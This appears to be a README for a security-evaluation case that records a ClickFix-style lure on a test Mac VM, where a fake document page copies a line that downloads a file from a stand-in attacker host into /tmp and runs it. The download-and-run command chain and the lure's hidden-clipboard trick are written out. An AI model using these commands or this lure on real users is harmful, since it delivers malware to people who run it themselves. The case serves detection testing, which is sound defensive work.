# ClickFix

A page tells the person that something must be fixed or installed before
they can go on, and gives them the fix: open Terminal, paste, press Return.
The page's button puts the line on the clipboard. The person runs the
attack themselves, so nothing is exploited and no download is ever
quarantined. MITRE ATT&CK has it as User Execution: Malicious Copy and
Paste (T1204.004).

This case follows a lure seen in December 2026. A meeting invitation linked, in its notes, to a page dressed as a
document-sharing service. The page said the document opens in a "secure
viewer" and gave three steps: open Terminal, click "Copy command", paste
and press Return. The line it showed was harmless. The line the button
copied was not: `echo "<base64>" | base64 -d | bash`, decoding to a `curl`
that skips certificate checks, saves a file in `/tmp` under a browser's
name from a bare address on port 8443, makes it executable and starts it
in the background with its output thrown away.

The recording is of a developer's Mac (a VM) where the person pastes that
line into their Terminal, and of nothing else they do.

## What happens in the recording

| step | what the sensor sees |
|---|---|
| 1 | the person's shell starts `base64 -d` and `bash`, the line's text on the command line of none of them but `echo`'s, which is the shell's own |
| 2 | that `bash` starts `curl -fsSk -o /tmp/firefox https://files.acme-docview.example/d/Qk7mPz4T`, which connects and writes the file |
| 3 | `chmod +x /tmp/firefox` |
| 4 | `/tmp/firefox` is started, in the background, and outlives the `bash` that started it |
| 5 | it connects to `files.acme-docview.example` four times in a minute and exits |

It opens no credential, browser, wallet or document file. The case asks
whether a download-and-run that the person typed is marked on its own,
before anything is taken.

`twin.sh` is the same kinds of acts by the person: two install lines pasted
from the tools' own pages, Bun's script piped to a shell, and Rust's
installer downloaded into `/tmp`, made executable and run.

## What is real and what is stood in

Real: every program and its parent, the command lines, the file written
and started in `/tmp`, the connections. The pasted line is the lure's own
but for the address, the path and the file's name.

Stood in:

- **The page and the clipboard.** Not recorded: a sensor sees neither. The
  line is typed into Terminal by keystrokes.
- **The attacker's server.** `files.acme-docview.example` is
  [`standin/registry.py`](../../standin/registry.py) on the host, over TLS
  on port 443. The lure's was a bare address on port 8443; here it is a
  name on 443, as the stand-in answers.
- **The file.** [`viewer.go`](viewer.go), built into a program, `viewer`, which is what
  is served. It is not kept here: build it before recording, with the line
  at the head of `viewer.go`. The lure's
  file was never fetched and what it did is not known to us. This one sends
  256 random bytes to the host it came from every fifteen seconds for a
  minute.
- **The server's address.** In the VM the name resolves to the host Mac, a
  private address. In the recording the stand-in's connections are given a
  public one ([`scrub.py`](../../scrub.py)), as an attacker's server has.
- **The names.** Made up. The lure's file was named for another browser.

## Not in the recording

- Whatever the real file did once started.
- The invitation, the page, the browser.

The payload runs only on a recording VM (`/etc/tangent-eval-vm`, and a
`files.acme-docview.example` that resolves to a private address) and exits
at once anywhere else.
